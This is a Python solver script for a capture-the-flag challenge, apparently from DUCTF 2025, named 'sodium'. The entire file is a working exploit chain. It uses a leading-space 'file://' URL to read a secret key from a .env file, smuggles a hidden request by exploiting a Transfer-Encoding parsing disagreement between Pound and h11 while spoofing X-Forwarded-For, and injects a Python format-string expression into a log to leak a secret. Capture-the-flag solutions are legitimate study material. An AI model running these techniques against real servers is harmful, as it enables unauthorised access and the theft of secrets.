#!/usr/bin/env python3
"""Local/remote solver for DUCTF 2025 -- sodium.

The target is a raw HTTP/1.1 endpoint.  Do not put a normalising HTTP proxy in
front of it: the Pound/h11 parsing disagreement is the primitive used here.
"""

import argparse
import re
import socket
import time
import warnings

# This container's site package set emits a version-skew warning on import.
# It is unrelated to the wire-level request parser used by this solver.
warnings.filterwarnings("ignore", category=Warning, module=r"requests")
import requests


def recv_all(sock: socket.socket) -> bytes:
    answer = b""
    while True:
        try:
            part = sock.recv(4096)
        except socket.timeout:
            break
        if not part:
            break
        answer += part
    return answer


def send_raw(host: str, port: int, payload: bytes, timeout: float = 2) -> bytes:
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(payload)
        return recv_all(sock)


def rpc_request(path: str, auth: str | None = None) -> bytes:
    headers = [
        f"GET {path} HTTP/1.1",
        "Host: dev.rpc-service.ductf",
        # The toy h11 loop incorrectly logs a state-dump with braces when it
        # sees Connection: close.  Those braces would break the later format
        # call, so close our TCP client instead of advertising this header.
        "Connection: keep-alive",
    ]
    if auth:
        headers.append(f"Auth-Key: {auth}")
    return ("\r\n".join(headers) + "\r\n\r\n").encode()


def observed_source_ip(host: str, port: int) -> str:
    """Ask the denied endpoint which address Pound supplied to h11."""
    response = send_raw(host, port, rpc_request("/ping"))
    found = re.search(rb"The IP recieved was: ([0-9.]+)", response)
    if not found:
        raise RuntimeError(f"could not find Pound's source address: {response!r}")
    return found.group(1).decode()


def leak_auth_key(base_url: str) -> str:
    """Use the leading-space urllib scheme-confusion bug after logging in."""
    session = requests.Session()
    customer = {"Host": "dev.customer.ductf"}
    # A unique name makes repeated local runs harmless.
    username = f"sodium-{time.time_ns()}"
    registration = session.post(
        base_url + "/register",
        headers=customer,
        data={"username": username, "password": "pass"},
        timeout=5,
    )
    if registration.status_code not in (200, 302):
        raise RuntimeError(f"registration failed: {registration.status_code}")
    login = session.post(
        base_url + "/login",
        headers=customer,
        data={"username": username, "password": "pass"},
        timeout=5,
    )
    if login.status_code not in (200, 302):
        raise RuntimeError(f"login failed: {login.status_code}")

    # urlparse(' file:///...').scheme is empty, but urlopen() strips the space
    # and handles the value as file://.
    page = session.post(
        base_url + "/",
        headers=customer,
        data={"url": " file:///home/customerapp/customer_app/.env"},
        timeout=5,
    ).text
    found = re.search(r"AUTHENTICATION_KEY=([0-9a-f]+)", page)
    if not found:
        raise RuntimeError("scanner did not disclose AUTHENTICATION_KEY")
    return found.group(1)


def smuggle_allowlist_update(auth: str, caller_ip: str) -> bytes:
    """Build a TE desync accepted differently by Pound 4.15 and h11 0.15.0."""
    hidden = (
        f"GET /update_allowlist?ip={caller_ip} HTTP/1.1\r\n"
        "Host: dev.rpc-service.ductf\r\n"
        f"Auth-Key: {auth}\r\n"
        "X-Forwarded-For: 127.0.0.1\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "0\r\n\r\n"
    )
    # h11 accepts XX as the two-byte chunk terminator; Pound does not consume
    # the following request as part of the frontend request.
    return (
        "GET /ping HTTP/1.1\r\n"
        "Host: dev.rpc-service.ductf\r\n"
        "Connection: keep-alive\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "5\r\n"
        "AAAAAXX2\r\n"
        f"{len(hidden) + 4:X}\r\n"
        "0\r\n\r\n"
        f"{hidden}"
    ).encode()


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=31880)
    args = parser.parse_args()
    base_url = f"http://{args.host}:{args.port}"

    print("[1/5] registering with the scanner and leaking its shared key")
    auth = leak_auth_key(base_url)
    print(f"      auth key: {auth}")

    caller_ip = observed_source_ip(args.host, args.port)
    print(f"[2/5] Pound reports this caller as {caller_ip}")

    print("[3/5] smuggling an allowlist update")
    # A response is deliberately not treated as success: the interesting request
    # is h11's next parse cycle, not Pound's response to the outer request.
    send_raw(args.host, args.port, smuggle_allowlist_update(auth, caller_ip))
    time.sleep(0.4)

    print("[4/5] placing a format expression into debug.log")
    poison = "/stats?x={config.__init__.__globals__[FLAG]}"
    poison_reply = send_raw(args.host, args.port, rpc_request(poison, auth))
    if b"500" not in poison_reply.split(b"\r\n", 1)[0]:
        raise RuntimeError(f"poisoning did not hit the parser error path: {poison_reply[:200]!r}")

    print("[5/5] rendering the log a second time")
    rendered = send_raw(args.host, args.port, rpc_request("/stats?get_log=1&get_config=1", auth))
    match = re.search(rb"DUCTF\{[^}\r\n]+\}", rendered)
    if not match:
        raise RuntimeError("flag was absent from stats response")
    print(match.group().decode())


if __name__ == "__main__":
    main()
